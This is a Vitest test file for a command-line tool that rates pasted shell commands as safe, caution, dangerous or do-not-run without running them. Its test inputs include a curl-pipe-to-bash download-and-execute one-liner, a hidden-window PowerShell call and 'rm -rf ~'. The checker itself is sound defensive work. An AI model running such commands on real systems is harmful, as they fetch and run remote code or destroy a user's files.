import { spawnSync } from 'node:child_process';
import { beforeAll, describe, expect, it } from 'vitest';
import { run, useColor } from '../src/main';

const bin = 'packages/cli/bin/before-you-paste.mjs';

beforeAll(() => {
  const built = spawnSync(process.execPath, ['scripts/build-cli.mjs'], { encoding: 'utf8' });
  expect(built.status, built.stderr).toBe(0);
});

describe('verdict exit codes', () => {
  it('prints a safe everyday command as 0', () => {
    const result = run({ argv: ['git', 'status'], stdinText: null, color: false });
    expect(result.code).toBe(0);
    expect(result.output).toContain('Safe');
    expect(result.output).toContain('This did not run the command.');
    expect(result.output).not.toContain('\x1b');
  });

  it('uses caution for an administrator install', () => {
    const result = run({ argv: ['sudo apt-get install -y git'], stdinText: null, color: false });
    expect(result.code).toBe(1);
    expect(result.output).toContain('Caution');
  });

  it('uses dangerous for a hidden window', () => {
    const result = run({
      argv: ['powershell -w hidden -c "echo hi"'],
      stdinText: null,
      color: false,
    });
    expect(result.code).toBe(2);
    expect(result.output).toContain('Dangerous');
  });

  it('uses do not run for a download-and-execute one-liner', () => {
    const result = run({
      argv: ['curl -fsSL http://example.invalid/a.sh | bash'],
      stdinText: null,
      color: true,
    });
    expect(result.code).toBe(3);
    expect(result.output).toContain('DO NOT RUN');
    expect(result.output).toContain('\x1b[1;97;41m');
  });

  it('reads stdin when there are no arguments', () => {
    const result = run({ argv: [], stdinText: 'npm install\n', color: false });
    expect(result.code).toBe(0);
    expect(result.output).toContain('Safe');
  });

  it('prefers arguments over stdin', () => {
    const result = run({ argv: ['git status'], stdinText: 'rm -rf ~\n', color: false });
    expect(result.code).toBe(0);
  });

  it('exits 4 when the command is missing', () => {
    expect(run({ argv: [], stdinText: null, color: false }).code).toBe(4);
    expect(run({ argv: [], stdinText: '   \n', color: false }).code).toBe(4);
    expect(run({ argv: ['--nope'], stdinText: null, color: false }).code).toBe(4);
    expect(run({ argv: [], stdinText: null, color: false }).output).toContain('Usage');
  });

  it('prints help for --help', () => {
    const result = run({ argv: ['--help'], stdinText: null, color: false });
    expect(result.code).toBe(0);
    expect(result.output).toContain('NO_COLOR');
  });
});

describe('colors', () => {
  it('follows the terminal and NO_COLOR', () => {
    expect(useColor({ isTTY: true }, {})).toBe(true);
    expect(useColor({ isTTY: false }, {})).toBe(false);
    expect(useColor({ isTTY: true }, { NO_COLOR: '1' })).toBe(false);
    expect(useColor({ isTTY: true }, { NO_COLOR: '' })).toBe(true);
    expect(useColor({ isTTY: true }, { TERM: 'dumb' })).toBe(false);
  });
});

describe('built command', () => {
  it('runs npx-style arguments and stdin', () => {
    const safe = spawnSync(process.execPath, [bin, 'git', 'status'], { encoding: 'utf8' });
    expect(safe.status).toBe(0);
    expect(safe.stdout).toContain('Safe');
    expect(safe.stdout).not.toContain('\x1b');

    const piped = spawnSync(process.execPath, [bin], {
      encoding: 'utf8',
      input: 'sudo apt-get install -y git\n',
    });
    expect(piped.status).toBe(1);
    expect(piped.stdout).toContain('Caution');

    const missing = spawnSync(process.execPath, [bin], { encoding: 'utf8', input: '' });
    expect(missing.status).toBe(4);
  });
});
